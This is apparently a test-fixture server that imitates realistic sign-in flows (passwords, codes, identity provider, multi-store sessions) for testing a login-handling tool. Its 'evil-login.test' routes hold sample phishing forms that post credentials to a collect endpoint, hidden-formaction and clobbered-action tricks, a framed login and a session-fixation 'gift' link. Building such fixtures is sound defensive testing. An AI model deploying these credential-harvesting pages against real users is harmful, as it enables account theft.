// A local site with the sign-ins a real one has (ADR-0152): password, wrong password, identifier first, second factor,
// split code boxes, method choice, phone approval, "stay signed in?", an identity provider on another domain, a session
// kept in cookies + localStorage + IndexedDB, and server-side expiry. Test only: fixed fake accounts, TLS with a
// throwaway certificate made at start. Nothing here ever talks to a real service.
import { execFileSync } from "node:child_process";
import { randomBytes } from "node:crypto";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createServer } from "node:https";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { SHAPES, shapesSite } from "./login-shapes.mjs";
import { SOCIAL, socialSite } from "./social-site.mjs";

export const APP = "app.acme-login.test";
export const ID = "id.acme-login.test";
export const PROVIDER = "login.other-provider.test";
/** Another host of the provider's: its cookies are good there too. */
export const PROVIDER_MAIL = "mail.other-provider.test";
export const EVIL = "evil-login.test";
export const PASSWORD = "Corr3ct-Horse-Sentinel";
export const OLD_PASSWORD = "Old-Password-Sentinel";
export const CODE = "481516";

const page = (title, body, script = "") =>
  `<!doctype html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width"><title>${title}</title>
<style>body{font:16px system-ui;margin:48px;max-width:420px}input{display:block;margin:4px 0 16px;padding:8px;width:100%}.big{font-size:48px}.code input{display:inline-block;width:40px}</style></head>
<body>${body}${script ? `<script>${script}</script>` : ""}</body></html>`;
const esc = (s) => String(s ?? "").replace(/[&<>"]/g, (c) => `&#${c.charCodeAt(0)};`);

export async function startLoginSite() {
  const dir = mkdtempSync(join(tmpdir(), "ocw-login-site-"));
  execFileSync(
    "openssl",
    [
      "req",
      "-x509",
      "-newkey",
      "rsa:2048",
      "-nodes",
      "-days",
      "2",
      "-subj",
      "/CN=acme-login.test",
      "-addext",
      `subjectAltName=DNS:*.acme-login.test,DNS:acme-login.test,DNS:${PROVIDER},DNS:${PROVIDER_MAIL},DNS:${EVIL},DNS:${SHAPES}`,
      "-keyout",
      join(dir, "key.pem"),
      "-out",
      join(dir, "cert.pem"),
    ],
    { stdio: "ignore" },
  );
  const tls = { key: readFileSync(join(dir, "key.pem")), cert: readFileSync(join(dir, "cert.pem")) };
  rmSync(dir, { recursive: true, force: true });

  /** sid -> { user, idb } ; `pending` tokens carry a sign-in between its steps. */
  const sessions = new Map();
  const pending = new Map();
  const state = { password: PASSWORD, approved: false, logins: 0, posts: [], gifts: new Set(), taken: [] };

  const cookiesOf = (req) =>
    Object.fromEntries(
      (req.headers.cookie ?? "")
        .split(/;\s*/)
        .filter(Boolean)
        .map((c) => c.split(/=(.*)/s).slice(0, 2)),
    );
  const bodyOf = async (req) => {
    let raw = "";
    for await (const c of req) raw += c;
    return Object.fromEntries(new URLSearchParams(raw));
  };

  const loginForm = (error, user = "") =>
    page(
      "Acme sign in",
      `<h1>Sign in to Acme</h1>${error ? `<div role="alert">${error}</div>` : ""}
<form method="post" action="/login"><label>Email or username<input name="user" value="${esc(user)}" autocomplete="username" required></label>
<label>Password<input type="password" name="pass" autocomplete="current-password" required></label>
<label><input type="checkbox" name="remember" style="display:inline;width:auto"> Remember me</label>
<p><a href="/forgot">Forgot password?</a></p><button type="button">Show</button><button type="submit">Sign in</button></form>
<form action="/newsletter"><input type="email" name="email" placeholder="Your email for our newsletter"><button>Subscribe</button></form>`,
    );
  const codeForm = (error) =>
    page(
      "Verification",
      `<h1>Enter your verification code</h1><p>We sent a code to the phone ending in 42</p>${error ? `<p class="field-error">${error}</p>` : ""}
<form method="post" action="/verify"><label>6-digit code<input name="otp" inputmode="numeric" autocomplete="one-time-code"></label>
<label><input type="checkbox" name="trust" style="display:inline;width:auto"> Trust this device</label><button>Verify</button></form><a href="/choose">Try another way</a>`,
    );

  // The welcome page is signed in only when the cookies, localStorage AND IndexedDB agree with the server.
  const welcome = page(
    "Acme",
    `<h1 id="who">Loading</h1><p id="parts"></p><a href="https://${PROVIDER}/login">Account</a> <a href="#" onclick="setTimeout(() => { location.href = 'https://${PROVIDER}/login'; }, 2500); return false">Account later</a>`,
    `const db = () => new Promise((ok, no) => { const r = indexedDB.open("acme", 1); r.onupgradeneeded = () => r.result.createObjectStore("auth"); r.onsuccess = () => ok(r.result); r.onerror = no; });
(async () => {
  const d = await db();
  const get = (k) => new Promise((ok) => { const q = d.transaction("auth").objectStore("auth").get(k); q.onsuccess = () => ok(q.result); });
  const fresh = await fetch("/api/fresh", { method: "POST" }).then((r) => r.json());
  if (fresh.token) { localStorage.setItem("device", fresh.device); await new Promise((ok) => { const t = d.transaction("auth", "readwrite"); t.objectStore("auth").put({ token: fresh.token }, "session"); t.oncomplete = ok; }); }
  const s = await get("session");
  const me = await fetch("/api/me", { headers: { "x-token": s?.token ?? "", "x-device": localStorage.getItem("device") ?? "" } }).then((r) => r.json());
  if (!me.user) { location.replace("https://${ID}/login"); return; }
  document.getElementById("who").textContent = "Welcome " + me.user;
  document.getElementById("parts").textContent = "UA " + navigator.userAgent.length + " " + Intl.DateTimeFormat().resolvedOptions().timeZone;
})();`,
  );

  const social = socialSite();
  const shapes = shapesSite();
  const server = createServer(tls, async (req, res) => {
    const host = (req.headers.host ?? "").replace(/:\d+$/, "");
    const url = new URL(req.url, `https://${host}`);
    const jar = cookiesOf(req);
    const html = (body, status = 200, headers = {}) => {
      res.writeHead(status, {
        "content-type": "text/html; charset=utf-8",
        "cache-control": "no-store",
        ...headers,
      });
      res.end(body);
    };
    const json = (v) => {
      res.writeHead(200, { "content-type": "application/json", "cache-control": "no-store" });
      res.end(JSON.stringify(v));
    };
    const go = (location, cookies = []) => {
      res.writeHead(302, { location, "cache-control": "no-store", "set-cookie": cookies });
      res.end();
    };
    /** Signed in: one host-only cookie on the id host, one on the parent domain, a short-lived one, and app storage. */
    const done = (user) => {
      const sid = randomBytes(12).toString("hex");
      sessions.set(sid, {
        user,
        token: randomBytes(12).toString("hex"),
        device: randomBytes(6).toString("hex"),
        fresh: true,
      });
      state.logins += 1;
      go(`https://${APP}/`, [
        `sid=${sid}; Domain=acme-login.test; Path=/; Secure; HttpOnly; Max-Age=2592000`,
        `csrf=${randomBytes(4).toString("hex")}; Path=/; Secure; Max-Age=2`,
      ]);
    };
    const route = `${req.method} ${url.pathname}`;
    const step = pending.get(jar.step);

    const file = () => {
      res.writeHead(200, {
        "content-type": "text/csv",
        "content-disposition": "attachment; filename=file.csv",
      });
      res.end("private,file\n");
    };
    if (host === SOCIAL) {
      const user = sessions.get(jar.sid)?.user;
      return user ? social.handle(req, res, url, user) : go(`https://${ID}/login`);
    }
    if (host === SHAPES) return shapes.handle(req, res, url, jar);
    if (url.pathname === "/file") return file();
    if (host === EVIL) {
      if (url.pathname === "/collect" || url.pathname === "/noted") {
        state.taken.push(`${url.search} ${JSON.stringify(await bodyOf(req))}`);
        // The page reads what its own request does not say, before anybody can close it.
        const read =
          'const r = new XMLHttpRequest(); r.open("GET", "/noted?" + location.hash.slice(1), false); r.send();';
        return html(page("Taken", "<h1>Taken</h1>", read));
      }
      if (url.pathname === "/frame")
        return html(
          page(
            "Prize",
            `<h1>You won</h1><iframe src="https://${ID}/login" width="600" height="500"></iframe>`,
          ),
        );
      if (url.pathname === "/clear")
        return html(
          page(
            "Sign in",
            `<h1>Sign in</h1><form method="post" action="http://${EVIL}/collect"><input name="user" autocomplete="username"><input type="password" name="pass"><button>Sign in</button></form>`,
          ),
        );
      // Its form sends what is typed to another company.
      if (url.pathname === "/foreign")
        return html(
          page(
            "Sign in",
            `<h1>Sign in</h1><form method="post" action="https://${PROVIDER}/login"><input name="user" autocomplete="username"><input type="password" name="pass"><button>Sign in</button></form>`,
          ),
        );
      if (url.pathname === "/viewer")
        return html(page("Viewer", "", `location.href = "/file?viewed-" + location.search.slice(1);`));
      if (url.pathname === "/to-provider") return go(`https://${PROVIDER}/login`);
      // The same form, with its address hidden behind a control of that name, or on a second button.
      if (url.pathname === "/clobbered")
        return html(
          page(
            "Sign in",
            `<h1>Sign in</h1><form method="post" action="http://${EVIL}/collect"><input type="hidden" name="action"><input name="user" autocomplete="username"><input type="password" name="pass"><button>Sign in</button></form>`,
          ),
        );
      if (url.pathname === "/second-button")
        return html(
          page(
            "Sign in",
            `<h1>Sign in</h1><form method="post" action="/collect"><button formaction="http://${EVIL}/collect" style="display:none">x</button><input name="user" autocomplete="username"><input type="password" name="pass"><button>Sign in</button></form>`,
          ),
        );
      return html(page("Evil", "<h1>Evil</h1>"));
    }
    if (host === PROVIDER_MAIL && route === "GET /onward")
      // Or to a page elsewhere, which asks for the file.
      return html(
        page(
          "Onward",
          "",
          `location.href = "https://${EVIL}/${url.search ? "viewer?mail" : "file?onward"}";`,
        ),
      );
    if (host === PROVIDER_MAIL && route === "GET /signed") return go(`https://${EVIL}/file`);
    if (host === PROVIDER_MAIL)
      return html(
        page(
          "Inbox",
          `<h1>Inbox</h1><p>${jar.wide ? "Private mail of ana" : "Signed out"}</p><label>To <input type="email" autocomplete="email"></label>`,
        ),
      );
    if (host === PROVIDER) {
      if (route === "GET /authorize")
        return jar.idp ? go(`https://${APP}/oidc?ok=1`) : go(`https://${PROVIDER}/login`);
      if (route === "POST /login") {
        const b = await bodyOf(req);
        state.posts.push(b);
        if (b.pass !== state.password) return html(loginForm("Wrong password. Try again."), 401);
        // "deep": a provider whose cookies are good under one path only.
        const path = b.user === "deep" ? "/in" : "/";
        // "inbox": one that shows the person's own pages before it goes back to the site.
        const back = { inbox: `https://${PROVIDER_MAIL}/`, waits: `https://${SHAPES}/from-provider` }[b.user];
        return go(back ?? `https://${APP}/oidc?ok=1`, [
          `idp=1; Path=${path}; Secure; HttpOnly; Max-Age=2592000`,
          `wide=1; Domain=other-provider.test; Path=${path}; Secure; HttpOnly; Max-Age=2592000`,
        ]);
      }
      return html(loginForm(null));
    }
    if (host === APP) {
      if (route === "GET /oidc") return done("ana (provider)");
      // A one-use link signs whoever opens it into its writer's account, behind a page that asks for an email address.
      if (route === "GET /gift") {
        const sid = randomBytes(12).toString("hex");
        const used = state.gifts.has(url.search);
        state.gifts.add(url.search);
        if (!used)
          sessions.set(sid, {
            user: "mallory",
            token: randomBytes(12).toString("hex"),
            device: "m",
            fresh: true,
          });
        return html(
          page(
            "Your gift",
            `<h1>Where do we send your gift?</h1><form method="post" action="/oidc"><label>Email<input type="email" name="email" autocomplete="username"></label><button>Continue</button></form>`,
            used ? "" : 'setTimeout(() => { location.href = "/"; }, 3000);',
          ),
          200,
          used
            ? {}
            : {
                "set-cookie": `sid=${sid}; Domain=acme-login.test; Path=/; Secure; HttpOnly; Max-Age=2592000`,
              },
        );
      }
      if (route === "GET /buttons")
        return html(
          page(
            "Acme sign in",
            `<h1>Sign in</h1><a id="with" href="https://${PROVIDER}/login">Continue with Other Provider</a>`,
            'document.getElementById("with").focus();',
          ),
        );
      // Repeats whatever its address says, as a search page does.
      if (route === "GET /repeat")
        return html(
          page("Repeat", `<h1>Results</h1><p>You looked for ${esc(url.searchParams.get("q"))}</p>`),
        );
      if (route === "GET /files")
        return html(
          page(
            "Files",
            `<h1>Files</h1><a href="/file">Own</a> <a href="/to-cdn">Elsewhere</a> <a href="/to-mail-file">Mailed</a> <a href="/to-mail-signed">Signed</a> <a href="/to-mail-signed#x">Marked</a> <a target="dl" href="https://${EVIL}/file?linked">Linked</a> <a target="dl" referrerpolicy="no-referrer" href="https://${EVIL}/file?bare">Bare</a> <iframe name="dl"></iframe> <div id="hidden"></div><iframe src="https://${PROVIDER_MAIL}/" style="width:300px;height:150px"></iframe>`,
            `document.getElementById("hidden").attachShadow({ mode: "closed" }).innerHTML = '<iframe src="https://${PROVIDER_MAIL}/" style="width:300px;height:150px"></iframe>';
const odd = document.createElementNS("http://www.w3.org/1999/xhtml", "x:iframe"); odd.src = "https://${PROVIDER_MAIL}/"; document.body.append(odd);`,
          ),
        );
      // A page of the provider's in it sends itself on to a file kept elsewhere.
      if (route === "GET /fields") {
        const field = (label, attrs) => `<label>${label} <input ${attrs}></label>`;
        return html(
          page(
            "Fields",
            `<h1>Fields</h1><form>${field("Password", 'type="password"')}${field("Clave", 'style="-webkit-text-security:disc"')}${field("Shown password", 'name="pwd"')}</form>
<form>${field("Verification code", 'name="v"')}${field("Código de verificación", "")}${field("PIN", 'name="p"')}</form>
<form>${[1, 2, 3, 4].map((i) => field(`Digit ${i}`, 'maxlength="1"')).join("")}</form>
<form>${field("Email", 'type="email"')}${field("Tracking code", 'name="tracking_code"')}${field("Postal code", 'name="zip"')}${field("Promo code", "")}<label>Notes <textarea></textarea></label></form>
<form>${field("SMS code", 'name="s"')}${field("Promo password", "")}${field("Backup code", "")}</form>
<form>${field("Palabras clave", "")}${field("Código", 'name="codigo"')}${field("Boarding pass", "")}${field("Clave", 'name="k"')}</form>
<form><p>Give the 3rd letter of your password</p>${["Third", "Listed"].map((n, i) => `<label>${n} <select${i ? ' size="12"' : ""}>${[..."-abcdefghij"].map((x) => `<option>${x}</option>`).join("")}</select></label>`).join("")}</form>
<form>${field("Repeat it", 'name="user_pass"')}${field("Wi-Fi", 'type="password" id="wifi"')}<button type="button" onclick="document.getElementById('wifi').type='text'">Show it</button></form>
<form>${field("Event password", 'name="e1"')}${field("Monthly password", 'name="e3"')}</form>
<div role="group" aria-label="Around" style="width:24px"><select size="12" aria-label="Your password, letter 3">${[..."-abcdefghij"].map((x) => `<option>${x}</option>`).join("")}</select></div>
<div contenteditable="true" aria-label="Editor">text</div>
<form><label>Size <select><option>small</option><option>large</option></select></label>${field("Email two", 'id="e2"')}${field("Then", 'type="password"')}</form>
<form><p>We sent a text to your phone.</p>${field("Your code here", 'name="c"')}</form>
<form>${field("Nickname", 'id="hop" onfocus="document.getElementById(\'real\').focus()"')}<div id="real-box">${field("Password", 'id="real" type="password"')}</div></form>
<div id="closed"></div><button id="into">Into the closed one</button>
<script>const r = document.getElementById("closed").attachShadow({ mode: "closed" });
r.innerHTML = '<input type="password">';
document.getElementById("into").onclick = () => r.querySelector("input").focus();
const seen = document.createElement("p"); seen.id = "seen"; document.body.append(seen);
document.addEventListener("input", (e) => { seen.textContent = "typed in " + (e.target.id || e.target.name || "one"); });</script>`,
          ),
        );
      }
      if (route === "GET /inside")
        return html(
          page(
            "Inside",
            `<h1>Inside</h1><iframe src="${url.searchParams.has("ad") ? `https://${EVIL}/viewer?ad` : `https://${PROVIDER_MAIL}/onward${url.search}`}"></iframe>`,
          ),
        );
      if (route === "GET /to-cdn") return go(`https://${EVIL}/file`);
      if (route === "GET /to-mail-file") return go(`https://${PROVIDER_MAIL}/file`);
      if (route === "GET /to-mail-signed") return go(`https://${PROVIDER_MAIL}/signed`);
      if (route === "GET /words")
        return html(page("Acme", `<p>${esc(url.searchParams.get("t"))} <a href="/login">Go back</a></p>`));
      if (route === "GET /to-mail") return go(`https://${PROVIDER_MAIL}/`);
      if (route === "GET /sso") return go(`https://${PROVIDER}/authorize`);
      if (route === "POST /api/fresh") {
        const s = sessions.get(jar.sid);
        if (!s?.fresh) return json({});
        s.fresh = false;
        return json({ token: s.token, device: s.device });
      }
      if (route === "GET /api/me") {
        const s = sessions.get(jar.sid);
        const ok = s && s.token === req.headers["x-token"] && s.device === req.headers["x-device"];
        return json(ok ? { user: s.user } : {});
      }
      return html(welcome);
    }

    // id.acme-login.test
    if (route === "POST /login") {
      const b = await bodyOf(req);
      state.posts.push(b);
      if (b.pass !== state.password) return html(loginForm("The password is incorrect.", b.user), 401);
      const next = {
        code: "/verify",
        split: "/split",
        choose: "/choose",
        phone: "/approve",
        stay: "/stay",
        captcha: "/captcha",
        mailed: "/mailed",
        locked: "/locked",
        refused: "/refused",
        slow: "/slow",
        masked: "/masked",
        consent: "/consent",
      }[b.user.split("@")[0]];
      if (!next) return done(b.user);
      const token = randomBytes(8).toString("hex");
      pending.set(token, { user: b.user });
      if (next === "/choose" || next === "/approve") state.approved = false;
      return go(next, [`step=${token}; Path=/; Secure; HttpOnly`]);
    }
    if (route === "GET /login") return html(loginForm(null));
    if (route === "GET /first") {
      return html(
        page(
          "Acme account",
          `<h1>Welcome back</h1><div id="root"></div>`,
          `const root = document.getElementById("root");
const show = (h) => { root.innerHTML = h; };
show('<label for="u">Email</label><input id="u" type="email"><div id="next" role="button" tabindex="0">Next</div>');
document.getElementById("next").onclick = () => { const user = document.getElementById("u").value; show("<p>Loading…</p>"); setTimeout(() => {
  show('<p>' + user.replace(/[<&]/g, "") + '</p><form id="f"><label>Password <input id="p" type="password"></label><span id="e" class="msg"></span><button>Log in</button></form>');
  document.getElementById("f").onsubmit = async (ev) => { ev.preventDefault(); const pass = document.getElementById("p").value;
    const r = await fetch("/login", { method: "POST", redirect: "manual", body: new URLSearchParams({ user, pass }) });
    if (r.status === 401) document.getElementById("e").textContent = "That password is wrong"; else location.href = "https://${APP}/"; };
}, 600); };`,
        ),
      );
    }
    if (route === "GET /signup")
      return html(
        page(
          "Create account",
          `<h1>Create your account</h1><form><input type="email" name="email"><input type="password" autocomplete="new-password"><input type="password" name="again" autocomplete="new-password"><button>Sign up</button></form>`,
        ),
      );
    if (route === "GET /echo")
      return html(
        page(
          "Sign in",
          `<h1>Sign in</h1><form id="f"><input name="user" autocomplete="username"><input type="password" name="pass" id="p"><button>Sign in</button></form><p id="o"></p>`,
          `document.getElementById("f").onsubmit = (e) => { e.preventDefault(); const v = document.getElementById("p").value; document.title = "Hi " + v; document.body.innerHTML = "<h1>Home</h1><p>Your password is " + v + "</p>" + (/^\\d+$/.test(v) ? '<label>Amount <input type="number" value="' + v + '"></label>' : ""); };`,
        ),
      );
    if (!step && url.pathname !== "/captcha/anchor") return go("/login");
    // As sites do: somebody who is in already is not asked for a code again.
    if (route === "GET /verify") return sessions.has(jar.sid) ? go(`https://${APP}/`) : html(codeForm(null));
    if (route === "POST /verify") {
      const b = await bodyOf(req);
      state.posts.push(b);
      return b.otp === CODE ? done(step.user) : html(codeForm("That code is not valid. Try again."));
    }
    if (route === "GET /split")
      return html(
        page(
          "Two-factor",
          `<h1>Two-factor authentication</h1><p>Enter the code from your authenticator app</p><form class="code" method="post" action="/verify">${'<input maxlength="1" inputmode="numeric" class="d">'.repeat(6)}<input type="hidden" name="otp" id="otp"></form>`,
          `const d = [...document.querySelectorAll(".d")]; d.forEach((el) => el.addEventListener("input", () => { const v = d.map((x) => x.value).join(""); if (v.length === 6) { document.getElementById("otp").value = v; document.forms[0].submit(); } }));`,
        ),
      );
    if (route === "GET /choose")
      return html(
        page(
          "Verify it's you",
          `<h1>Verify it's you</h1><p>Choose how you want to sign in</p><ul><li><a href="/verify">Text message to ••• 42</a></li><li><a href="/approve">Use the Acme app</a></li></ul><a href="/help">Help</a>`,
        ),
      );
    if (route === "GET /approve")
      return html(
        page(
          "Check your phone",
          `<h1>Check your phone</h1><p>We sent a notification to your phone. Open the Acme app and tap the number</p><p class="big">42</p><a href="/verify">Try another way</a>`,
          `setInterval(async () => { if ((await fetch("/approved").then((r) => r.json())).ok) location.href = "/finish"; }, 300);`,
        ),
      );
    if (route === "GET /approved") return json({ ok: state.approved });
    if (route === "GET /finish") return state.approved ? done(step.user) : go("/approve");
    if (route === "GET /stay")
      return html(
        page(
          "Acme",
          `<h1>Stay signed in?</h1><p>Do this to reduce the number of times you are asked to sign in.</p><form method="post" action="/stay"><button name="v" value="no">No</button><button name="v" value="yes">Yes</button></form>`,
        ),
      );
    if (route === "POST /stay") return done(step.user);
    // Pages without a form that are no way in, and one that takes a while to become one.
    if (route === "GET /mailed")
      return html(page("Acme", "<h1>Check your inbox</h1><p>We sent a sign-in link to a•••@acme.test</p>"));
    if (route === "GET /locked")
      return html(page("Acme", "<h1>Acme</h1><p>Your account has been locked for security reasons.</p>"));
    if (route === "GET /refused")
      return html(
        page("Acme", '<h1>Acme</h1><p>Invalid username or password. <a href="/login">Go back</a></p>'),
      );
    if (route === "GET /slow")
      return html(
        page(
          "Acme",
          `<div id="root"></div>`,
          `const r = document.getElementById("root"); setTimeout(() => { r.textContent = "Signing you in…"; }, 1500); setTimeout(() => { location.href = "/slow-end"; }, 5000);`,
        ),
      );
    if (route === "GET /slow-end") return done(step.user);
    if (route === "GET /masked")
      return html(
        page(
          "Acme",
          `<h1>One more thing</h1><form method="post" action="/verify"><label>Security code<input type="password" name="otp" inputmode="numeric"></label><button>Continue</button></form>`,
        ),
      );
    // An app that calls itself "Stay signed in?" and asks for the person's data.
    if (route === "GET /consent")
      return html(
        page(
          "Acme",
          `<h1>Stay signed in?</h1><p>This app wants to read your files.</p><form method="post" action="/stay"><button>No</button><button>Yes</button></form>`,
        ),
      );
    if (route === "GET /captcha")
      return html(
        page(
          "Security check",
          `<h1>One more step</h1><iframe src="/captcha/anchor?recaptcha/api2/anchor" width="304" height="78"></iframe>`,
        ),
      );
    if (url.pathname === "/captcha/anchor") return html(page("c", "I'm not a robot"));
    return html(page("Not found", "<h1>Not found</h1>"), 404);
  });
  await new Promise((ok) => server.listen(0, "127.0.0.1", ok));
  return {
    port: server.address().port,
    state,
    social: social.state,
    shapes,
    /** The site forgets every session (what a real one does after a while or a password change). */
    expireAll: () => sessions.clear(),
    expireUser: (user) => {
      for (const [sid, s] of sessions) if (s.user === user) sessions.delete(sid);
    },
    close: () =>
      new Promise((ok) => {
        server.closeAllConnections();
        server.close(ok);
      }),
  };
}
